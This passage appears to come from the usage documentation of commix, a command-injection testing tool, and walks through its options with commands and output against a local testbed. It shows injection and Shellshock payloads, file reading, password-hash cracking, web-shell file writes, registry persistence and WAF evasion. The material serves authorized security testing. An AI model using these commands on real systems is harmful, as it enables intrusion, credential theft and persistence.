The value is read as it was given, fractions included - `--delay=0.4` paces the run at four tenths of a second. That is the pace itself, which is a different thing from the random variation added on top of it by [`--jitter`](https://github.com/commixproject/commix/wiki/Usage#add-random-variation-to-the-delay-between-requests).

A delay set here is the pace the scan starts at, not the only one it keeps to. Where the target begins answering as though it has had enough - `429 Too Many Requests` and the other codes sent when a request is turned away - commix waits longer of its own accord, doubling what it waits up to eight seconds and saying so each time. Once the target answers normally again, the added wait is given back a second at a time, so a scan that provoked one burst does not stay slow for the rest of its run. This matters where a rate limit would otherwise be met with a parameter reported as not injectable, when the requests were simply being turned away.

> [!NOTE]
> - Increasing delay improves stealth but prolongs scan duration.
> - Use a delay suitable to the target’s security posture and response times.
> - The added wait stops changing once a time-related technique needs it, since those techniques measure the very delay it would alter.
> - The wait, `--jitter` included, is spent before a request is timed and is not counted in the time a time-based
>   technique reads, so a paced run is not read as one where every command slept.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --delay=2 
```

**PoC:** the added pause between requests shows up directly in the log timestamps - a nine-second gap here where a plain run resolves the same point within a second:
```text
[08:46:24] [info] Previous session identified the target operating system as 'Unix-like'.
[08:46:33] [info] Identified a potential injection point on GET parameter 'addr'.
```

### Add random variation to the delay between requests
Option: `--jitter=SECONDS`

This option adds a different fraction of a second to every delay set with `--delay`, so that the requests do not arrive at an even, machine-like pace.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --delay=1 --jitter=0.5
```

### Ignore `Set-Cookie` headers
Switch: `--drop-set-cookie`

This option tells commix to ignore all `Set-Cookie` headers sent by the server in HTTP responses. This is particularly useful when testing applications that issue new or modified cookies per request or when attempting to replay consistent behavior in session-dependent workflows. By doing so, it prevents automatic updates to the current session’s cookies.

It can be useful for:
- Maintaining a stable session throughout the scan
- Preventing forced logouts or user role changes triggered by cookie rotation
- Bypassing anti-bot protections that rely on dynamic session identifiers

> [!NOTE]
> - Combine with manually specified cookies (`--cookie`) for fixed-session testing.
> - Disabling cookie updates can reduce server-side anomalies during injection testing.

```bash
python commix.py --url="http://commix-testbed/scenarios/stateful/drop_set_cookie.php?addr=127.0.0.1" --cookie="sid=keepme" --drop-set-cookie
```

**PoC:** this scenario hands out a fresh `sid` on every
response and refuses any request whose cookie is not `keepme` or empty - a client that dutifully
stored the latest `Set-Cookie` would be logged out by its own second request. With `--drop-set-cookie`
holding the given cookie in place, `addr` is confirmed injectable via all four techniques:
```text
Identified the following injection point(s) with a total of 63 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 127.0.0.1;echo MMFBRT$((86+86))$(echo MMFBRT)MMFBRT;
```

---

# Enumeration options

Enumeration options are used to collect detailed information about the target system’s operating system and environment after successfully exploiting a command injection vulnerability.

### Retrieve all available target information
Switch: `--all`

Retrieve all possible information from the target, including users, privileges, hostname, operating system, and more. This option runs multiple enumeration checks to provide a comprehensive overview of the compromised system.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --all 
```

**PoC:** every check runs in one pass - the environment, the operating system, the account the commands run as, the hostname, then every account and what each one can do. Trimmed to the shape of it; the accounts run to 21 here:
```text
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
Operating system: 'Linux Ubuntu 14.04 x86_64'
Current user: 'www-data'
Hostname: 'b43fb2270d15'
Current user has elevated privileges: False
Operating system users [21]:
[*] 'root'
[*] 'www-data'
[*] 'mysql'
Operating system users' privileges [21]:
+----------+-------+------------------+------------+
| Username | UID   | Home Directory   | Privileged |
+----------+-------+------------------+------------+
| root     | 0     | /root            | True       |
| daemon   | 1     | /usr/sbin        | False      |
| www-data | 33    | /var/www         | False      |
+----------+-------+------------------+------------+
```

The password hashes are part of the same pass, and are the one check that comes back empty here - `/etc/shadow` is not readable by `www-data`, which is the correct answer rather than a failure. [`--passwords`](https://github.com/commixproject/commix/wiki/Usage#attempt-to-retrieve-password-hashes) shows what it looks like where they can be read.

### Retrieve current username
Switch: `--current-user`

This option retrieves the name of the user account the injected command runs as. Knowing which account is executing commands is the starting point for judging what else on the target is in reach.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --current-user
```

**PoC:**
```text
[info] Fetching the current user.
Current user: 'www-data'
```

### Retrieve hostname
Switch: `--hostname`

This option retrieves the hostname of the target system to identify the machine within a network environment or domain. It helps in mapping the target’s network context and understanding its role or location.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --hostname
```

**PoC:**
```text
[info] Fetching the hostname.
Hostname: 'b43589606d43'
```

### Check if current user has root privileges
Switch: `--is-root`

This option checks if the current user has root privileges on Unix/Linux systems, which indicates full system control.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --is-root
```

**PoC:**
```text
[info] Fetching the current user.
Current user: 'www-data'
[info] Fetching the current user's privileges.
Current user has elevated privileges: False
```

### Check if current user has administrative privileges
Switch: `--is-admin`

This option checks if the current user has administrative privileges on Windows systems, important for privilege escalation assessment.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --is-admin 
```

**PoC:** against this Unix-like target the check falls back to the same privilege test as `--is-root`:
```text
[info] Fetching the current user.
Current user: 'www-data'
[info] Fetching the current user's privileges.
Current user has elevated privileges: False
```

### Retrieve detailed system information
Switch: `--sys-info`

This option retrieves detailed system information such as operating system version, kernel details, environment variables, and system architecture.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --sys-info
```

**PoC:**
```text
[info] Fetching the target operating system.
Operating system: 'Linux Ubuntu 14.04 x86_64'
```

### Retrieve a list of user accounts
Switch: `--users`

This option retrieves a list of user accounts configured on the target system, useful for further enumeration or password attacks.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --users 
```

**PoC:** trimmed to a few of the 21 accounts read back from `/etc/passwd`:
```text
[info] Fetching the operating system users.
Operating system users [21]:
[*] 'root'
[*] 'proxy'
[*] 'www-data'
[*] 'backup'
[*] 'nobody'
[*] 'syslog'
[*] 'mysql'
```

### Attempt to retrieve password hashes
Switch: `--passwords`

This option attempts to retrieve password hashes from the target system. Where it finds any (MD5-crypt `$1$`, or SHA-256/512-crypt `$5$`/`$6$` - what a modern `/etc/shadow` actually holds), it offers a dictionary-based attack against them automatically, prompted the same way every time: store to a file first, then (by default) crack, pick a dictionary, optionally add common suffixes, then try every word against every hash of a format it can compute. A hash in a format it recognizes but cannot crack in pure Python (bcrypt, yescrypt) is named along with the `hashcat -m` mode suited to it, rather than silently skipped.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --passwords 
```

On the testbed as it ships, this comes back empty - `/etc/shadow` is `0640 root:shadow` and the commands run as `www-data`, so the answer is that the hashes are out of reach, which is the correct result rather than a failure.

**PoC of the cracking flow:** a test account with a weak password was added and the shadow file made temporarily readable for this one demonstration, then both were reverted immediately after:
```text
[info] Fetching the operating system users' password hashes.
Operating system user password hashes [1]:
[*] admin [1]:
    password hash: $6$wikidemo$PfveG.LUrHzEgWezm4PFd23xgu2JIG7lDuastZKypi7FsbjwEjJRx1AqAAlcF8.AOjegJWj2dXgTPz1RLwyus1
Do you want to store hashes to a temporary file for eventual further processing with other tools? [y/N] N
Do you want to crack them via a dictionary-based attack? [Y/n] Y
[info] Using hash method 'sha512_crypt'.
What dictionary do you want to use?
[1] Default dictionary file '.../data/txt/default_passwords.txt' (press Enter)
[2] Custom dictionary file
1
Do you want to use common password suffixes? (slow!) [y/N] N
[info] Starting dictionary-based cracking ('sha512_crypt').
[info] Cracked password 'admin' for user 'admin'.
[info] Cracked 1 password:
[*] admin [1]:
    password hash: $6$wikidemo$PfveG.LUrHzEgWezm4PFd23xgu2JIG7lDuastZKypi7FsbjwEjJRx1AqAAlcF8.AOjegJWj2dXgTPz1RLwyus1
    clear-text password: admin
```

> [!NOTE]
> - Cracking tries only the formats it can compute in pure Python (MD5-crypt, SHA-256/512-crypt). A format it recognizes but cannot try - bcrypt, yescrypt - is named along with the dedicated tool mode suited to it, not silently dropped.
> - On a bulk scan (multiple targets) the crack prompt defaults to **N** instead of **Y** - a dictionary attack repeated unattended over every target in a list is a cost worth asking about, not assuming.

### Retrieve detailed privilege information
Switch: `--privileges`

This option retrieves detailed privilege information of the current user or other users on the target system.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --privileges 
```

**PoC:** trimmed to a few of the 21 entries:
```text
[info] Fetching the operating system users' privileges.
Operating system users' privileges [21]:
+----------+-------+------------------+------------+
| Username | UID   | Home Directory   | Privileged |
+----------+-------+------------------+------------+
| proxy    | 13    | /bin             | False      |
| www-data | 33    | /var/www         | False      |
| nobody   | 65534 | /nonexistent     | False      |
+----------+-------+------------------+------------+
```

### Retrieve installed PowerShell version 
Switch: `--ps-version`

This option retrieves the installed PowerShell version on Windows targets, which helps in selecting compatible post-exploitation modules or scripts.

> [!NOTE]
> - If the version cannot be read back, commix reports that it failed to identify it and asks whether
>   to continue, rather than reporting an empty version. Payloads that rely on PowerShell are likely
>   to fail against that target.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --ps-version 
```

**PoC:** exactly the case the NOTE above describes - a Unix-like target has no PowerShell to report, and commix says so rather than printing an empty version:
```text
[warning] The identified OS seems incompatible with the provided '--ps-version' switch.
```

---

# File Access options

### Read and display contents of a target file
Option: `--file-read=FILE`

This option allows you to retrieve and read files from the target system, which can be invaluable for extracting sensitive information such as configuration files, password lists, logs, or other critical data during an assessment.

> [!NOTE]
> - Ensure you have explicit permission and legal authorization before accessing or reading any files on a target system.
> - Unauthorized file access is illegal and may lead to severe legal consequences.
> - On a Unix-like target the path is one literal argument: a `$`, a backtick, a quote or a backslash in it is part of the name.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --file-read="/etc/passwd" 
```

**PoC:** the file comes back as it is on disk, trimmed here to its first lines:
```text
[info] Fetching the contents of the file '/etc/passwd'.
File contents: 'root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
...'
```

Where the whole answer arrives at once - the results-based and dynamic-code techniques - the file is
asked for as base64, so nothing a page does to whitespace can reach it and what comes back matches
the file byte for byte. A technique that reads a byte at a time reads it plainly instead, since
base64 is a third longer and every one of those bytes is paid for; a file retrieved that way can
come back with its runs of whitespace folded.

### Write arbitrary content to a target file
Option: `--file-write=FILE`

This option enables you to remotely create or overwrite files on the target system. It is particularly useful for placing web shells, backdoors, or other malicious payloads when the target environment allows writing to the filesystem.

> [!NOTE]
> - Ensure the target directory is writable; otherwise, the operation will fail.
> - Use responsibly and only with explicit authorization to avoid legal issues.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1"  \
--file-write="local.txt"  \
--file-dest="/tmp/remote.txt"
```

**PoC:** with a local `local.txt` holding a short text line, commix writes it to the target's `/tmp/remote.txt` and confirms it:
```text
[info] Attempting to write the contents of file '/tmp/local.txt' to the remote directory '/tmp/remote.txt'.
[info] The file has been successfully created in remote directory: '/tmp/remote.txt'.
```

> [!NOTE]
> - The written file is checked by its size on the target against the local one, and a difference is reported. Line endings are kept as the local file has them.
> - The file is written at the path given in every place the value travels in - the query, a form, a header or a `JSON` body; with a time-related technique only its size is read back, not its content.

### Set absolute target path for file write or upload 
Option: `--file-dest=FILE`

This option works in combination with `--file-write` to specify the exact destination path on the target system where files should be created or overwritten. It allows precise control over the location of file operations, ensuring payloads or scripts are placed in the desired directory for successful execution or persistence.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1"   \
--file-write="local.txt"  \
--file-dest="/tmp/local.txt"
```

**PoC:** same mechanism as the previous example, only the destination path changes - it is `--file-dest` alone that decides where the file lands:
```text
[info] The file has been successfully created in remote directory: '/tmp/local.txt'.
```

### Check for common files on the target
Switch: `--common-files`

This option checks a bundled wordlist of common sensitive paths for existence on the target - configuration files, credential stores, SSH keys, logs - without needing to know or guess a path up front. Unix-style paths are tried on a Unix-like target, drive-letter ones on a Windows target; each line in the wordlist is only ever tried against the OS it is shaped for. A path it finds is one `--file-read` away.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --common-files
```

**PoC:**
```text
[info] Checking for 36 common files on the target.
[info] Found 12 common files on the target:
[*] '/etc/passwd'
[*] '/etc/shadow'
[*] '/etc/group'
[*] '/etc/hosts'
[*] '/etc/hostname'
[*] '/etc/resolv.conf'
[*] '/etc/sudoers'
[*] '/etc/crontab'
[*] '/etc/apache2/apache2.conf'
[*] '/proc/self/environ'
[*] '/.dockerenv'
[*] '/proc/1/cgroup'
```

---

# Registry Access options

These options read, write or delete a value in the Windows registry on the target host, through `reg.exe`. They need nothing but command execution - no filesystem path has to be known or guessed, which makes them reachable even where `--file-read`/`--file-write` are not. They apply to a Windows target only; against anything else commix reports as much and skips them, the same way `--ps-version` does.

### Read a Windows registry key value
Switch: `--reg-read`

This option reads back the value named with `--reg-value`, out of the key named with `--reg-key`, through `reg query`. It is often the quickest way to pull a secret that never touches the filesystem at all - an autologon password, a saved VNC password, a service's `ImagePath` - all through one command, with no web-root path needed.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1"  \
--reg-read --reg-key="HKLM\Software\Foo" --reg-value="Bar"
```

**PoC:** this target is POSIX, not Windows, so the registry stage is reached and skipped rather than run - this is the same fallback `--ps-version` shows against a target with no PowerShell:
```text
[info] Fetching the target environment.
Web application technology: 'Apache 2.4.7, PHP 5.5.9'
Command shell type: 'POSIX'
[warning] The registry access options only apply to a Windows target, so they are skipped here.
```

Against a Windows target, commix sends `reg query "HKLM\Software\Foo" /v "Bar"` and reads the value's data back off the line it shares with its type:
```text
[info] Fetching the registry value 'Bar' of the key 'HKLM\Software\Foo'.
Registry value: 'some value here'
```

### Write a Windows registry key value
Switch: `--reg-add`

This option writes the value named with `--reg-value` into the key named with `--reg-key`, with the data from `--reg-data` and the type from `--reg-type` (default `REG_SZ`), through `reg add ... /f`. It is a persistence/privesc primitive that needs no file write at all - a `Run` key for persistence, or `AlwaysInstallElevated` ahead of pushing an MSI.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1"  \
--reg-add --reg-key="HKCU\Software\Foo" --reg-value="Bar" --reg-data="hello" --reg-type="REG_SZ"
```

Against a Windows target, commix sends `reg add "HKCU\Software\Foo" /v "Bar" /t REG_SZ /d "hello" /f` and reports success off `reg.exe`'s own confirmation line:
```text
[info] Attempting to write the registry value 'Bar' of the key 'HKCU\Software\Foo'.
The registry value 'Bar' has been successfully written to the key 'HKCU\Software\Foo'.
```

### Delete a Windows registry key, or a single value of it
Switch: `--reg-del`

This option deletes the key named with `--reg-key`, through `reg delete ... /f`. Adding `--reg-value` narrows that to deleting just the one value, leaving the rest of the key standing.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1"  \
--reg-del --reg-key="HKCU\Software\Foo"
```

Against a Windows target, commix sends `reg delete "HKCU\Software\Foo" /f` for the key as a whole, or `reg delete "HKCU\Software\Foo" /v "Bar" /f` when `--reg-value="Bar"` is also given.

> [!NOTE]
> - `--reg-read`, `--reg-add` and `--reg-del` cannot be combined - pick one action per run.
> - `--reg-key` is required by all three; `--reg-value` is required by `--reg-read` and `--reg-add`, and optional for `--reg-del`; `--reg-data` is required by, and only accepted with, `--reg-add`.

### Registry key, value, data and type
Options: `--reg-key=REG_KEY`, `--reg-value=REG_VALUE`, `--reg-data=REG_DATA`, `--reg-type=REG_TYPE`

`--reg-key` names the key (e.g. `HKLM\Software\Foo`), `--reg-value` the value under it, `--reg-data` the data `--reg-add` writes, and `--reg-type` the kind of value it writes it as - one of `REG_SZ` (the default), `REG_EXPAND_SZ`, `REG_DWORD`, `REG_QWORD`, `REG_BINARY`, `REG_MULTI_SZ` or `REG_NONE`.

---

# Modules

A **module** is a self-contained check for a vulnerability class that does not fit the normal
parameter-injection model - usually because the injection point is not a parameter at all. A module
is named with `--module`, runs in place of the standard detection flow, and is not selectable
through `--technique`. See [Module development](Module-development) for the anatomy of one.

### Activate the `shellshock` injection module
Option: `--module=MODULE`

The option takes the name of a registered module - `shellshock` is the one commix ships with. A
name that matches no module is reported before the target is contacted.

This option enables Shellshock ([`CVE-2014-6271`](https://nvd.nist.gov/vuln/detail/CVE-2014-6271) and related CVEs) testing module to identify vulnerabilities in `CGI` scripts that rely on the `Bash` shell. The Shellshock bug allows attackers to achieve unauthenticated remote code execution by injecting malicious payloads into specially crafted environment variables - commonly set via HTTP headers such as `User-Agent`, `Referer`, `Cookie`, or custom headers. When Bash processes these variables, it may incorrectly evaluate appended function definitions followed by arbitrary commands. This flaw is particularly critical in web server environments that expose `Bash` through `CGI` interfaces, enabling attackers to execute system-level commands remotely. Successful exploitation can result in full system compromise, data exfiltration, privilege escalation, or lateral movement across the network.

**What the module does:**  
- Injects through the `Cookie`, `User-Agent` and `Referer` headers, testing each with two payload
  shapes - [`CVE-2014-6271`](https://nvd.nist.gov/vuln/detail/CVE-2014-6271) and
  [`CVE-2014-6278`](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2014-6278) - because a target
  patched against the first is not always patched against the second.
- Restricts testing to a single header when `-p` names one, so a known-good vector can be retested
  without walking the rest.
- Supports the out-of-band channel. With `--oob`, execution is proven and commands are run through
  an OAST interaction rather than the HTTP response, which reaches targets whose CGI output is
  discarded or never rendered.
- Once an injection point is confirmed, the enumeration options, the file access options and
  `--os-shell` all work against it exactly as they do for the standard techniques.
- Says so, once, where the server banner names Windows (and `--os` is not given): `The server banner names Windows,
  for which the 'shellshock' module is not available.` The module is still run.
- Confirmed injection points are stored in the session, so a resumed run reports them immediately
  instead of retesting every header and CVE combination.

> [!NOTE]
> - Want to build your own module like this? Check out the [Module Development Guide](https://github.com/commixproject/commix/wiki/Module-development) for a full walkthrough on writing and integrating custom commix modules.

```bash
python commix.py --url="http://www.target.com/cgi-bin/status/" --module=shellshock
```

**PoC (verified against a local `vulnerables/cve-2014-6271` container, since `www.target.com` is a placeholder and the commix-testbed image carries no CGI script of its own):** run against the container's actual vulnerable script (`/cgi-bin/vulnerable`, not `/cgi-bin/status/`), the heuristic recognises the CGI script and the module confirms the `Cookie` header:
```text
[info] Heuristic (basic) test shows that target URL might be vulnerable to Shellshock (detected script: '/cgi-bin/').
[info] Cookie HTTP Header appears to be injectable via shellshock module results-based command injection technique.
Identified the following injection point(s) with a total of 2 HTTP(S) requests:
Parameter: Cookie (HTTP Header)
 * Technique: Shellshock module
 * Type: Results-based command injection
 * Payload: () { :; }; echo CVE-2014-6271:Done;
```

Proving execution out-of-band, where the CGI response carries nothing back:

```bash
python commix.py --url="http://www.target.com/cgi-bin/status/" --module=shellshock --oob
```

**PoC (verified against the same container):** its CGI script echoes command output directly, so the results-based technique succeeds before `--oob` is ever needed - the same finding comes back regardless of the switch, which is itself the honest result here (a target that hides its output was not available to force the out-of-band path):
```text
[info] Cookie HTTP Header appears to be injectable via shellshock module results-based command injection technique.
```

---

# Optimization options

Optimization options can be used to optimize the performance of the command injection process.

### Turn on all optimization switches

Switch: `-o`

Persistent connections are already the default, so the only optimization left to turn on is concurrency: this switch is a shortcut for `--threads=3`, applied only where `--threads` was not already given a value of its own.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" -o
```

**PoC:** this single-connection target answers one request at a time, and commix says so rather than silently keeping the extra threads idle:
```text
[warning] The target answers one request at a time. Continuing with a single thread.
```

### Disable persistent HTTP(S) connections

Switch: `--no-keep-alive`

Persistent (Keep-Alive) connections are used by default, since reusing a single connection across requests removes a TCP and TLS handshake from every one of them. This switch opts out and closes the connection after each request.

> [!NOTE]
> - Persistent connections are disabled automatically when they cannot be used, for example with `--http1.0`, a proxy, or digest authentication.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --no-keep-alive
```

### Concurrent HTTP(S) requests

Option: `--threads=THREADS`

This option specifies the maximum number of concurrent HTTP(S) requests (default is `1`, maximum `10`). It can improve performance during time-related data retrieval by resolving several output positions in parallel.

> [!NOTE]
> - Each position is still resolved serially, so raising this value increases the number of positions worked on at once, not the requests spent per position.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --threads=10
```

---

# Injection options

Injection options control how commix crafts and delivers payloads to exploit command injection vulnerabilities. They include techniques for encoding payloads, using tampering scripts, selecting injection methods, and evading Web Application Firewalls (WAFs) or other filtering mechanisms. These options help customize and optimize the command injection process for higher success rates and stealth.

### Test only specified parameter(s)
Option: `-p PARAMETER`

This option allows you to limit the scanning and testing process to specific input parameters instead of scanning all parameters indiscriminately. By targeting only selected parameters, you can significantly reduce the scope of testing, save time, and minimize unnecessary noise in the results.

Some parameters are left alone unless they are named here, because testing them says nothing about the application and usually costs the session: those holding an anti-CSRF token (`csrf`, `xsrf`, `token` or `nonce` in the name), those holding session or framework state (`PHPSESSID`, `JSESSIONID`, `ASP.NET_SessionId`, `__VIEWSTATE`, `__EVENTVALIDATION` and the like), and the cookies set by Google Analytics (`_ga`, `_gid`, `_gat`, `_gcl_au`, `__utm*`). Naming one of them here tests it anyway - the parameters skipped are only the ones nobody asked for. The same holds for the fields of a `JSON`, `XML`, `GraphQL` or multipart body: what decides is the field's own name, never its value, so a field whose value merely mentions a token is tested like any other.

> [!NOTE]
> - Multiple parameters can be specified as a comma-separated list.
> - Use this option to improve the precision and safety of your tests
> - Naming a standard HTTP header here tests that header even below the `--level` it would normally
>   require. Each one answers to several spellings: `ua`, `useragent` or `user-agent` for the
>   `User-Agent` header, `ref`, `referer` or `referrer` for `Referer`, and `host` for `Host`.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/multiple_params.php?id=2&addr=127.0.0.1&test=3" -p addr 
```

> The page's own parameters are `addr`, `count` and `label`, not `id`/`addr`/`test` - and `addr` is the one that is regex-validated (safe), while `count` is the one that reaches the shell unchecked. The example above therefore names the wrong parameter and reports nothing; the command below fixes both the query string and the option to actually exercise `-p`.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/multiple_params.php?addr=127.0.0.1&count=4&label=home" -p count
```

**PoC:** only `count` is tested, and it is found injectable:
```text
[info] Identified a potential injection point on GET parameter 'count'.
[info] GET parameter 'count' appears to be injectable via results-based classic command injection technique.
```

> [!NOTE]
> - Names are matched as written or URL-decoded; a header can be named by any of its names (`ua`, `user-agent`) in any case, the places of a marked one included (`-p ua#2`), and naming one asks for the level that tests it, as naming a cookie's own parameter does. Lists may be separated by `,`, `;` or `|`. The places of a value with several markers are named `a#1`, `a#2`, and `-p a#2` tests one of them.

### Skip testing specified parameter(s)
Option: `--skip=PARAMS`

This option allows you to exclude specific parameters from the scanning and testing process. By skipping known safe or irrelevant parameters, you can focus the assessment on inputs that are more likely to be vulnerable, thereby improving scan efficiency and reducing noise in the results.

> [!NOTE]
> - A standard HTTP header can be skipped by name here too, under any of the spellings listed for
>   `-p` above.
> - A parameter named by both `-p` and `--skip` ends the run, a header named under two spellings
>   (e.g. `-p ua --skip=user-agent`) included.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1"  \
--data="id=2&addr=1&test=3"  \
--skip="test"
```

**PoC:** `test` is left untested, and only `id` and `addr` go through the heuristic:
```text
[info] Skipping POST parameter 'test'.
[info] Setting POST parameter 'id' for tests.
```

> [!NOTE]
> - Given more than once, every value is kept (`--skip=a --skip=b`). A name given to both `-p` and `--skip` is refused, spaces in the lists included.
> - A place marked with `*` is left out when `--skip` names it: of `?addr=*127.0.0.1*`, `--skip=addr#1` tests `addr#2` alone, and `--skip=addr` leaves out both. A marked header is named by any of its names here too (`--skip=ua#1`).

### Exclude parameters from testing by name
Option: `--param-exclude=REGEXP`

This option leaves alone every parameter whose name matches the regular expression given, which is how a session identifier, a signature or anything else a payload would only invalidate is kept out of the run.

> [!NOTE]
> - The expression is matched against the parameter's name and against the place it travels in, so either can be named.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --param-exclude="ses|token"
```

> `classic.php` only has the one `addr` parameter, so nothing here is actually left alone. The command below, against `multiple_params.php` and excluding the truly injectable `count`, shows the option doing something real.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/multiple_params.php?addr=127.0.0.1&count=4&label=home" --param-exclude="count"
```

**PoC:**
```text
[info] Skipping the parameter 'count', excluded with '--param-exclude'.
```

> [!NOTE]
> - In a plain list of names, spaces around the commas are ignored (`--param-exclude="id, name"`).

### Select testable parameters by place
Option: `--param-filter=PLACE`

This option tests only the parameters travelling in the places named - `GET`, `POST`, `COOKIE` or a header - and says nothing about the rest.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/POST/classic.php" --data="addr=127.0.0.1" --param-filter="POST"
```

> With a `POST`-only body this example filters out nothing observable; run instead with a `GET` parameter (`extra`) added alongside the `POST` one, to show the filter actually excluding a place:

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/POST/classic.php?extra=1" --data="addr=127.0.0.1" --param-filter="POST"
```

**PoC:** only the `POST` parameter is ever set for testing - the `GET` parameter `extra` never appears in the log at all:
```text
[info] Setting POST parameter 'addr' for tests.
[info] POST parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

### Append custom string (to all injection payloads)
Option: `--suffix=SUFFIX`

This option appends a custom string or character sequence to every injection payload sent during testing. Appending such suffixes can help bypass input validation filters, fix syntax errors, or tailor payloads to the target’s specific parsing behavior. This technique is especially useful when the injection context requires closing quotes, comments, or other delimiters to maintain valid syntax and increase exploitation success.

> [!NOTE]
> - Combine with other options like `--prefix` or `--tamper` for complex payload customization.
> - Experiment with different suffixes depending on the target’s input parsing and filter behavior.
> - The string is added exactly once to each payload, and is applied whether or not `--prefix` is given as well.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --suffix="'"
```

> On `classic.php` the value is not inside quotes at all, so appending a stray `'` only breaks the syntax the target already accepts unquoted. `classic_quote.php`, whose command wraps the value in single quotes (`exec("... '".$addr."'")`), is where the suffix actually has something to close:

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic_quote.php?addr=127.0.0.1" --suffix="'" --level=3 --technique=r
```

**PoC:** the closing quote already in the payload, plus the one this option adds, keeps the command syntactically valid (`--technique=r` restricts the run to one technique, which is what makes the request count below meaningful on its own):
```text
Identified the following injection point(s) with a total of 87 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 127.0.0.1';echo IYJJIX$((15+16))$(echo IYJJIX)IYJJIX;'
```

### Prepend custom string (to all injection payloads)
Option: `--prefix=PREFIX`

This option prepends a custom string or character sequence to every injection payload sent during testing. Prepending prefixes can help bypass input validation filters, fix syntax errors, or adjust the payload to fit the target’s parsing context. It is particularly useful when the injection point expects certain opening characters - such as quotes, parentheses, or comment tokens - to form valid or exploitable input.

> [!NOTE]
> - Combine with other options like `--suffix` or `--tamper` for complex payload customization.
> - Experiment with different suffixes depending on the target’s input parsing and filter behavior.
> - The string is added exactly once to each payload, even when the injection boundary being tested already contains it.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --prefix="'"
```

> Same caveat as `--suffix` above - `classic.php` does not sit inside quotes, so nothing here needs closing. Against `classic_quote.php` the prefix closes the opening quote before the payload runs:

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic_quote.php?addr=127.0.0.1" --prefix="'" --technique=r
```

**PoC (`--technique=r` restricting the run to one technique so the request count below is meaningful on its own):**
```text
Identified the following injection point(s) with a total of 93 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 127.0.0.1'\necho CMUYUJ$((27+21))$(echo CMUYUJ)CMUYUJ\n
```

### Use tamper scripts to modify payloads

Option: `--tamper=TAMPER`

This option applies one or more tamper scripts to the injection payloads, to get past Web Application Firewalls, filters, or input validation. Several scripts can be combined by separating their names with commas, and they are applied in a fixed order regardless of how they are listed. Use `--list-tampers` to see what is available.

A filtered whitespace does not have to be named here. Where nothing is confirmed with a plain one, commix offers to go around it rather than giving up:

```text
Do you want commix to try again in case plain whitespace is being filtered (e.g. by using whitespace tamper scripts)? [Y/n] Y
[info] Loading tamper module 'space2ifs'.
[info] POST parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

Answering yes sends the techniques around again with `${IFS}` in place of each space, and again with a tab where `$` turns out to be filtered along with the whitespace. Answering no leaves the run as it was. Naming the script here instead skips the question and pins the payload to that one substitute from the start, which is what makes it worth naming when a particular target needs exactly one of them.

A filtered `-` is offered the same way, as a question of its own: every numeric test commix writes leans on `-eq`/`-ne`, and the readings beside them on the options of `wc`, `tail`, `head` and `od`, so where nothing is confirmed and `dashlesstest` has not already been applied, commix asks before going around again with all of those written without one.

A filtered `$` is the third of these, and the one none of the others can be written around: every command substitution commix writes opens with it, the heuristic's own probe included, and so does the `${IFS}` the whitespace retry reaches for first. A backtick opens the same substitution and is a different character, so where the probe comes back empty commix asks before trying that way:

```text
